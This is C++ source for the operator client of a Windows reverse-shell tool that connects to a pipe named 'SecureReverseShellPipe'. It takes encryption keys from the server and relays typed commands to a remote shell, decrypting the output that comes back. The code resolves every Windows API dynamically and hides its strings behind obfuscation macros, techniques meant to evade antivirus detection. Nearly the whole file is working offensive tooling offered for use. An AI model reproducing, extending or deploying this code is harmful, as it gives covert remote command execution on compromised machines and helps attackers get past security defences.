// Command Pipe Client
#define _SILENCE_CXX17_CODECVT_HEADER_DEPRECATION_WARNING 
#define _SILENCE_ALL_CXX17_DEPRECATION_WARNINGS
#define _WINSOCK_DEPRECATED_NO_WARNINGS
#include <windows.h>
#include <iostream>
#include <string>
#include <thread>
#include <atomic>
#include <vector>
#include <memory>
#include <conio.h>
#include "crypto_utils.h"
#include "crypt.h"

std::atomic<bool> running(true);

static FARPROC GetProcess(const char* module, const char* proc)
{
    HMODULE h = ::GetModuleHandleA(module);
    if (!h) h = ::LoadLibraryA(module);
    if (!h) return nullptr;
    return ::GetProcAddress(h, proc);
}

template <typename T>
static T GP(const char* module, const char* proc)
{
    return reinterpret_cast<T>(GetProcess(module, proc));
}

using PFN_GetLastError = DWORD(WINAPI*)();
using PFN_GetTickCount = DWORD(WINAPI*)();
using PFN_Sleep = VOID(WINAPI*)(DWORD);
using PFN_WaitForSingleObject = DWORD(WINAPI*)(HANDLE, DWORD);
using PFN_ReadFile = BOOL(WINAPI*)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
using PFN_WriteFile = BOOL(WINAPI*)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
using PFN_PeekNamedPipe = BOOL(WINAPI*)(HANDLE, LPVOID, DWORD, LPDWORD, LPDWORD, LPDWORD);
using PFN_CreatePipe = BOOL(WINAPI*)(PHANDLE, PHANDLE, LPSECURITY_ATTRIBUTES, DWORD);
using PFN_GetExitCodeProcess = BOOL(WINAPI*)(HANDLE, LPDWORD);
using PFN_TerminateProcess = BOOL(WINAPI*)(HANDLE, UINT);
using PFN_CreateProcessW = BOOL(WINAPI*)(LPCWSTR, LPWSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCWSTR, LPSTARTUPINFOW, LPPROCESS_INFORMATION);
using PFN_CloseHandle = BOOL(WINAPI*)(HANDLE);
using PFN_ExitProcess = VOID(WINAPI*)(UINT);
using PFN_CreateNamedPipeW = HANDLE(WINAPI*)(LPCWSTR, DWORD, DWORD, DWORD, DWORD, DWORD, DWORD, LPSECURITY_ATTRIBUTES);
using PFN_CreateFileW = HANDLE(WINAPI*)(LPCWSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
using PFN_MultiByteToWideChar = int(WINAPI*)(UINT, DWORD, LPCCH, int, LPWSTR, int);
using PFN_WideCharToMultiByte = int(WINAPI*)(UINT, DWORD, LPCWCH, int, LPSTR, int, LPCCH, LPBOOL);
using PFN_WaitNamedPipeW = BOOL(WINAPI*)(LPCWSTR, DWORD);
using PFN_SetNamedPipeHandleState = BOOL(WINAPI*)(HANDLE, LPDWORD, LPDWORD, LPDWORD);
using PFN_SetConsoleOutputCP = BOOL(WINAPI*)(UINT);
using PFN_SetConsoleCP = BOOL(WINAPI*)(UINT);
using PFN_GetConsoleOutputCP = UINT(WINAPI*)();
using PFN_GetConsoleCP = UINT(WINAPI*)();

static PFN_GetLastError         pGetLastError = nullptr;
static PFN_GetTickCount         pGetTickCount = nullptr;
static PFN_Sleep                pSleep = nullptr;
static PFN_WaitForSingleObject  pWaitForSingleObject = nullptr;
static PFN_ReadFile             pReadFile = nullptr;
static PFN_WriteFile            pWriteFile = nullptr;
static PFN_PeekNamedPipe        pPeekNamedPipe = nullptr;
static PFN_CreatePipe           pCreatePipe = nullptr;
static PFN_GetExitCodeProcess   pGetExitCodeProcess = nullptr;
static PFN_TerminateProcess     pTerminateProcess = nullptr;
static PFN_CreateProcessW       pCreateProcessW = nullptr;
static PFN_ExitProcess          pExitProcess = nullptr;
static PFN_CloseHandle           pCloseHandle = nullptr;
static PFN_CreateNamedPipeW     pCreateNamedPipeW = nullptr;
static PFN_CreateFileW          pCreateFileW = nullptr;
static PFN_MultiByteToWideChar pMultiByteToWideChar = nullptr;
static PFN_WideCharToMultiByte pWideCharToMultiByte = nullptr;
static PFN_WaitNamedPipeW      pWaitNamedPipeW = nullptr;
static PFN_SetNamedPipeHandleState pSetNamedPipeHandleState = nullptr;
static PFN_SetConsoleOutputCP pSetConsoleOutputCP = nullptr;
static PFN_SetConsoleCP pSetConsoleCP = nullptr;
static PFN_GetConsoleOutputCP pGetConsoleOutputCP = nullptr;
static PFN_GetConsoleCP pGetConsoleCP = nullptr;


static bool DynApiInit()
{
    std::string GetLastErrorStr = SKA("GetLastError");
    std::string GetTickCountStr = SKA("GetTickCount");
    std::string SleepStr = SKA("Sleep");
    std::string WaitForSingleObjectStr = SKA("WaitForSingleObject");
    std::string ReadFileStr = SKA("ReadFile");
    std::string WriteFileStr = SKA("WriteFile");
    std::string PeekNamedPipeStr = SKA("PeekNamedPipe");
    std::string CreatePipeStr = SKA("CreatePipe");
    std::string GetExitCodeProcessStr = SKA("GetExitCodeProcess");
    std::string TerminateProcessStr = SKA("TerminateProcess");
    std::string CreateProcessWStr = SKA("CreateProcessW");
    std::string ExitProcessStr = SKA("ExitProcess");
    std::string CloseHandleStr = SKA("CloseHandle");
    std::string CreateNamedPipeWStr = SKA("CreateNamedPipeW");
	std::string CreateFileWStr = SKA("CreateFileW");
	std::string MultiByteToWideCharStr = SKA("MultiByteToWideChar");
	std::string WideCharToMultiByteStr = SKA("WideCharToMultiByte");
	std::string WaitNamedPipeWStr = SKA("WaitNamedPipeW");
	std::string SetNamedPipeHandleStateStr = SKA("SetNamedPipeHandleState");
	std::string SetConsoleOutputCPStr = SKA("SetConsoleOutputCP");
	std::string SetConsoleCPStr = SKA("SetConsoleCP");
	std::string GetConsoleOutputCPStr = SKA("GetConsoleOutputCP");
	std::string GetConsoleCPStr = SKA("GetConsoleCP");
    char* kernel32 = (char*)SKA("kernel32.dll");


    if (!pGetLastError)        pGetLastError = GP<PFN_GetLastError>(kernel32, GetLastErrorStr.c_str());
    if (!pGetTickCount)        pGetTickCount = GP<PFN_GetTickCount>(kernel32, GetTickCountStr.c_str());
    if (!pSleep)               pSleep = GP<PFN_Sleep>(kernel32, SleepStr.c_str());
    if (!pWaitForSingleObject) pWaitForSingleObject = GP<PFN_WaitForSingleObject>(kernel32, WaitForSingleObjectStr.c_str());
    if (!pReadFile)            pReadFile = GP<PFN_ReadFile>(kernel32, ReadFileStr.c_str());
    if (!pWriteFile)           pWriteFile = GP<PFN_WriteFile>(kernel32, WriteFileStr.c_str());
    if (!pPeekNamedPipe)       pPeekNamedPipe = GP<PFN_PeekNamedPipe>(kernel32, PeekNamedPipeStr.c_str());
    if (!pCreatePipe)          pCreatePipe = GP<PFN_CreatePipe>(kernel32, CreatePipeStr.c_str());
    if (!pGetExitCodeProcess)  pGetExitCodeProcess = GP<PFN_GetExitCodeProcess>(kernel32, GetExitCodeProcessStr.c_str());
    if (!pTerminateProcess)    pTerminateProcess = GP<PFN_TerminateProcess>(kernel32, TerminateProcessStr.c_str());
    if (!pCreateProcessW)      pCreateProcessW = GP<PFN_CreateProcessW>(kernel32, CreateProcessWStr.c_str());
    if (!pExitProcess)         pExitProcess = GP<PFN_ExitProcess>(kernel32, ExitProcessStr.c_str());
    if (!pCloseHandle)         pCloseHandle = GP<PFN_CloseHandle>(kernel32, CloseHandleStr.c_str());
    if (!pCreateNamedPipeW)    pCreateNamedPipeW = GP<PFN_CreateNamedPipeW>(kernel32, CreateNamedPipeWStr.c_str());
	if (!pCreateFileW)         pCreateFileW = GP<PFN_CreateFileW>(kernel32, CreateFileWStr.c_str());
	if (!pMultiByteToWideChar) pMultiByteToWideChar = GP<PFN_MultiByteToWideChar>(kernel32, MultiByteToWideCharStr.c_str());
	if (!pWideCharToMultiByte) pWideCharToMultiByte = GP<PFN_WideCharToMultiByte>(kernel32, WideCharToMultiByteStr.c_str());
	if (!pWaitNamedPipeW)      pWaitNamedPipeW = GP<PFN_WaitNamedPipeW>(kernel32, WaitNamedPipeWStr.c_str());
	if (!pSetNamedPipeHandleState) pSetNamedPipeHandleState = GP<PFN_SetNamedPipeHandleState>(kernel32, SetNamedPipeHandleStateStr.c_str());
	if (!pSetConsoleOutputCP)  pSetConsoleOutputCP = GP<PFN_SetConsoleOutputCP>(kernel32, SetConsoleOutputCPStr.c_str());
	if (!pSetConsoleCP)        pSetConsoleCP = GP<PFN_SetConsoleCP>(kernel32, SetConsoleCPStr.c_str());
	if (!pGetConsoleOutputCP)  pGetConsoleOutputCP = GP<PFN_GetConsoleOutputCP>(kernel32, GetConsoleOutputCPStr.c_str());
	if (!pGetConsoleCP)        pGetConsoleCP = GP<PFN_GetConsoleCP>(kernel32, GetConsoleCPStr.c_str());

    bool ok =
        pGetLastError &&
        pGetTickCount &&
        pSleep &&
        pWaitForSingleObject &&
        pReadFile &&
        pWriteFile &&
        pPeekNamedPipe &&
        pCreatePipe &&
        pGetExitCodeProcess &&
        pTerminateProcess &&
        pCreateProcessW &&
        pCloseHandle &&
        pCreateNamedPipeW &&
        pCreateFileW &&
		pMultiByteToWideChar &&
		pWideCharToMultiByte &&
		pWaitNamedPipeW &&
		pSetNamedPipeHandleState &&
		pSetConsoleOutputCP &&
        pSetConsoleCP &&
		pGetConsoleOutputCP &&
		pGetConsoleCP &&
        pExitProcess;

    if (ok) {
        return true;
    }

    wprintf(SKW(L"[!] DynApiInit(): FAILED (missing one or more functions)\n"));

    if (!pGetLastError)        wprintf(SKW(L"    - missing: GetLastError\n"));
    if (!pGetTickCount)        wprintf(SKW(L"    - missing: GetTickCount\n"));
    if (!pSleep)               wprintf(SKW(L"    - missing: Sleep\n"));
    if (!pWaitForSingleObject) wprintf(SKW(L"    - missing: WaitForSingleObject\n"));
    if (!pReadFile)            wprintf(SKW(L"    - missing: ReadFile\n"));
    if (!pWriteFile)           wprintf(SKW(L"    - missing: WriteFile\n"));
    if (!pPeekNamedPipe)       wprintf(SKW(L"    - missing: PeekNamedPipe\n"));
    if (!pCreatePipe)          wprintf(SKW(L"    - missing: CreatePipe\n"));
    if (!pGetExitCodeProcess)  wprintf(SKW(L"    - missing: GetExitCodeProcess\n"));
    if (!pTerminateProcess)    wprintf(SKW(L"    - missing: TerminateProcess\n"));
    if (!pCreateProcessW)      wprintf(SKW(L"    - missing: CreateProcessW\n"));
    if (!pExitProcess)         wprintf(SKW(L"    - missing: ExitProcess\n"));
    if (!pCloseHandle)         wprintf(SKW(L"    - missing: CloseHandle\n"));
    if (!pCreateNamedPipeW)    wprintf(SKW(L"    - missing: CreateNamedPipeW\n"));
	if (!pCreateFileW)         wprintf(SKW(L"    - missing: CreateFileW\n"));
	if (!pMultiByteToWideChar) wprintf(SKW(L"    - missing: MultiByteToWideChar\n"));
	if (!pWideCharToMultiByte) wprintf(SKW(L"    - missing: WideCharToMultiByte\n"));
	if (!pWaitNamedPipeW)      wprintf(SKW(L"    - missing: WaitNamedPipeW\n"));
	if (!pSetNamedPipeHandleState) wprintf(SKW(L"    - missing: SetNamedPipeHandleState\n"));
	if (!pSetConsoleOutputCP)  wprintf(SKW(L"    - missing: SetConsoleOutputCP\n"));
	if (!pSetConsoleCP)        wprintf(SKW(L"    - missing: SetConsoleCP\n"));
	if (!pGetConsoleOutputCP)  wprintf(SKW(L"    - missing: GetConsoleOutputCP\n"));
	if (!pGetConsoleCP)        wprintf(SKW(L"    - missing: GetConsoleCP\n"));

    return false;
}



// OEM (CP866) в UTF-8
std::string OEMToUTF8(const char* oem_str, size_t length) {
    if (length == 0) return "";

    // OEM (866) -> Unicode
    int wide_len = pMultiByteToWideChar(CP_OEMCP, 0, oem_str, (int)length, NULL, 0);
    if (wide_len <= 0) return std::string(oem_str, length);

    std::wstring wide_str(wide_len, L'\0');
    pMultiByteToWideChar(CP_OEMCP, 0, oem_str, (int)length, &wide_str[0], wide_len);

    // Unicode -> UTF-8
    int utf8_len = pWideCharToMultiByte(CP_UTF8, 0, wide_str.c_str(), wide_len, NULL, 0, NULL, NULL);
    if (utf8_len <= 0) return std::string(oem_str, length);

    std::string utf8_str(utf8_len, '\0');
    pWideCharToMultiByte(CP_UTF8, 0, wide_str.c_str(), wide_len, &utf8_str[0], utf8_len, NULL, NULL);

    return utf8_str;
}

class SecurePipeClient {
private:
    HANDLE hPipe;
    std::vector<BYTE> encryptionKey;
    std::vector<BYTE> hmacKey;
    std::vector<BYTE> iv;
    std::thread receiveThread;
    std::atomic<bool> receiving;

public:
    SecurePipeClient() : hPipe(INVALID_HANDLE_VALUE), receiving(false) {
        encryptionKey.resize(32);  // 256-bit
        hmacKey.resize(32);        // 256-bit
        iv.resize(16);             // 128-bit
    }

    ~SecurePipeClient() {
        Disconnect();
    }

    bool Connect() {
        std::cout << SKA("[*] Connecting to named pipe...\n");
        std::wstring PIPE_NAME = SKW(L"\\\\.\\pipe\\SecureReverseShellPipe");
        int retryCount = 0;
        const int maxRetries = 10;

        while (running && retryCount < maxRetries) {
            hPipe = pCreateFileW(
                (wchar_t*)PIPE_NAME.c_str(),
                GENERIC_READ | GENERIC_WRITE,
                0,
                NULL,
                OPEN_EXISTING,
                FILE_ATTRIBUTE_NORMAL,
                NULL
            );

            if (hPipe != INVALID_HANDLE_VALUE) {
                break;
            }

            DWORD error = pGetLastError();
            if (error != ERROR_PIPE_BUSY) {
                std::cout << SKA("[!] Could not open pipe. Error: ") << error << SKA("\n");
                return false;
            }

            if (!pWaitNamedPipeW((wchar_t*)PIPE_NAME.c_str(), 3000)) {
                std::cout << SKA("[!] Could not open pipe: timeout\n");
                return false;
            }

            retryCount++;
            pSleep(500);
        }

        if (hPipe == INVALID_HANDLE_VALUE) {
            std::cout << SKA("[!] Failed to connect after ") << maxRetries << SKA(" retries\n");
            return false;
        }

        std::cout << SKA("[+] Connected to named pipe\n");

        DWORD mode = PIPE_READMODE_MESSAGE;
        if (!pSetNamedPipeHandleState(hPipe, &mode, NULL, NULL)) {
            std::cout << SKA("[!] Failed to set pipe mode: ") << GetLastError() << SKA("\n");
            return false;
        }

        if (!ExchangeKeys()) {
            std::cout << SKA("[!] Key exchange failed\n");
            return false;
        }

        std::cout << SKA("[+] Secure channel established\n");

        receiving = true;
        receiveThread = std::thread(&SecurePipeClient::ReceiveLoop, this);

        return true;
    }

    void Disconnect() {
        receiving = false;
        running = false;

        if (receiveThread.joinable()) {
            receiveThread.join();
        }

        if (hPipe != INVALID_HANDLE_VALUE) {
            pCloseHandle(hPipe);
            hPipe = INVALID_HANDLE_VALUE;
        }
    }

    bool SendEncrypted(const std::vector<BYTE>& data) {
        if (hPipe == INVALID_HANDLE_VALUE) return false;

        std::vector<BYTE> encrypted;
        if (!CryptoUtils::EncryptAndSign(encryptionKey, hmacKey, iv, data, encrypted)) {
            std::cerr << SKA("[!] Encryption failed\n");
            return false;
        }

        DWORD bytesWritten;
        BOOL result = pWriteFile(hPipe, encrypted.data(), (DWORD)encrypted.size(), &bytesWritten, NULL);

        if (!result) {
            DWORD error = pGetLastError();
            if (error != ERROR_NO_DATA && error != ERROR_BROKEN_PIPE) {
                std::cerr << SKA("[!] WriteFile failed: ") << error << SKA("\n");
            }
            return false;
        }

        return true;
    }

    bool SendChar(char c) {
        std::vector<BYTE> data = { (BYTE)c };
        return SendEncrypted(data);
    }

    bool SendString(const std::string& str) {
        std::vector<BYTE> data(str.begin(), str.end());
        return SendEncrypted(data);
    }

private:
    bool ExchangeKeys() {
        std::cout << SKA("[*] Receiving encryption keys...\n");

        const DWORD timeout = 10000;
        DWORD startTime = pGetTickCount();

        while (running && (pGetTickCount() - startTime) < timeout) {

            DWORD bytesAvailable = 0;
            if (pPeekNamedPipe(hPipe, NULL, 0, NULL, &bytesAvailable, NULL)) {
                if (bytesAvailable >= 80) {
                    BYTE buffer[256];
                    DWORD bytesRead;

                    if (pReadFile(hPipe, buffer, sizeof(buffer), &bytesRead, NULL)) {
                        if (bytesRead == 80) {
                            encryptionKey.assign(buffer, buffer + 32);
                            hmacKey.assign(buffer + 32, buffer + 64);
                            iv.assign(buffer + 64, buffer + 80);

                            std::cout << SKA("[*] Keys received successfully\n");

                            std::vector<BYTE> ack = { 0x41, 0x43, 0x4B }; // "ACK"
                            std::vector<BYTE> encryptedAck;

                            if (CryptoUtils::EncryptAndSign(encryptionKey, hmacKey, iv, ack, encryptedAck)) {
                                DWORD bytesWritten;
                                if (pWriteFile(hPipe, encryptedAck.data(), (DWORD)encryptedAck.size(), &bytesWritten, NULL)) {
                                    std::cout << SKA("[+] Key exchange completed\n");
                                    return true;
                                }
                            }
                        }
                        else {
                            std::cout << SKA("[!] Invalid key size: ") << bytesRead << (" bytes\n");
                        }
                    }
                    break;
                }
            }
            pSleep(100);
        }

        std::cout << SKA("[!] Key exchange timeout\n");
        return false;
    }

    void ReceiveLoop() {
        std::cout << SKA("[*] Starting receive loop\n");

        UINT originalOutputCP = pGetConsoleOutputCP();
        UINT originalCP = pGetConsoleCP();


        pSetConsoleOutputCP(CP_UTF8);

        while (receiving && hPipe != INVALID_HANDLE_VALUE) {

            DWORD bytesAvailable = 0;
            if (!pPeekNamedPipe(hPipe, NULL, 0, NULL, &bytesAvailable, NULL)) {
                DWORD error = pGetLastError();
                if (error == ERROR_BROKEN_PIPE || error == ERROR_PIPE_NOT_CONNECTED) {
                    std::cout << SKA("\n[!] Connection lost\n");
                    receiving = false;
                    running = false;
                    break;
                }
                Sleep(10);
                continue;
            }

            if (bytesAvailable > 0) {

                std::vector<BYTE> buffer(bytesAvailable);
                DWORD bytesRead;

                if (pReadFile(hPipe, buffer.data(), (DWORD)buffer.size(), &bytesRead, NULL)) {
                    buffer.resize(bytesRead);

                    std::vector<BYTE> decrypted;
                    if (CryptoUtils::DecryptAndVerify(encryptionKey, hmacKey, iv, buffer, decrypted)) {
                        if (!decrypted.empty()) {

                            std::string utf8_output = OEMToUTF8(
                                reinterpret_cast<const char*>(decrypted.data()),
                                decrypted.size()
                            );

                            std::cout << utf8_output;
                            std::cout.flush();
                        }
                    }
                    else {
                        std::cerr << SKA("\n[!] Decryption failed\n");
                    }
                }
                else {
                    DWORD error = pGetLastError();
                    if (error == ERROR_BROKEN_PIPE || error == ERROR_PIPE_NOT_CONNECTED) {
                        std::cout << SKA("\n[!] Connection lost\n");
                        receiving = false;
                        running = false;
                        break;
                    }
                }
            }

            pSleep(10);
        }

        pSetConsoleOutputCP(originalOutputCP);
        pSetConsoleCP(originalCP);

        std::cout << SKA("[*] Receive loop stopped\n");
    }
};


int startPipeClient() {

    pSetConsoleOutputCP(CP_UTF8);
    pSetConsoleCP(CP_UTF8);

    HANDLE hConsole = GetStdHandle(STD_OUTPUT_HANDLE);

    if (hConsole == INVALID_HANDLE_VALUE) {
        std::cout << SKA("Error getting console handle!") << std::endl;
        return 1;
    }

    std::cout << SKA("=== Secure Pipe Command Client ===\n");

    SecurePipeClient client;

    if (!client.Connect()) {
        std::cout << SKA("[!] Failed to connect to server\n");
        return 1;
    }

    std::cout << SKA("\n=== Interactive Shell Started ===\n");
    std::cout << SKA("Type commands (Enter to execute)\n");


    CONSOLE_SCREEN_BUFFER_INFO consoleInfo;
    GetConsoleScreenBufferInfo(hConsole, &consoleInfo);
    WORD originalAttributes = consoleInfo.wAttributes;

    SetConsoleTextAttribute(hConsole, FOREGROUND_RED | FOREGROUND_INTENSITY);

    std::cout << SKA("For KILL Pipe Server Type commmand: echo 1>%TEMP%\\killpipenow\n");
    std::cout << SKA("Ctrl+C or type command exitpipenow to exit\n");
    SetConsoleTextAttribute(hConsole, originalAttributes);
    std::cout << SKA("==================================\n\n");

    pSleep(1000);

    std::string exitStr = SKA("exitpipenow");
    std::string quitStr = SKA("quitpipenow");

    while (running) {
        std::cout << "> ";
        std::cout.flush();

        std::string command;
        char ch;

        while (running) {
            if (_kbhit()) {
                ch = _getch();

                if (ch == '\r') {
                    std::cout << SKA("\n");
                    command += '\n';
                    break;
                }

                if (ch == '\b') {
                    if (!command.empty()) {
                        command.pop_back();
                        std::cout << SKA("\b \b");
                    }
                    continue;
                }

                if (ch == 0x03) {
                    running = false;
                    client.SendChar(0x03);
                    break;
                }

                if (ch >= 32 && ch <= 126) {
                    command += ch;
                    std::cout << ch;
                    client.SendChar(ch);
                }
            }

            pSleep(10);
        }

        if (!running) break;

        if (!command.empty() && command.back() == '\n') {
            client.SendChar('\r');
            client.SendChar('\n');
        }

        std::string cmdWithoutNewline = command;
        if (!cmdWithoutNewline.empty() && cmdWithoutNewline.back() == '\n') {
            cmdWithoutNewline.pop_back();
        }

        if (cmdWithoutNewline == exitStr || cmdWithoutNewline == quitStr) {
            running = false;
            break;
        }
    }

    client.Disconnect();
    std::cout << SKA("\n[*] Connection closed\n");


    return 0;
}

int main() {
    if (!DynApiInit()) {
        wprintf(SKW(L"[!] Failed to initialize dynamic API\n"));
        return 1;
    }
    startPipeClient();
    return 0;
}
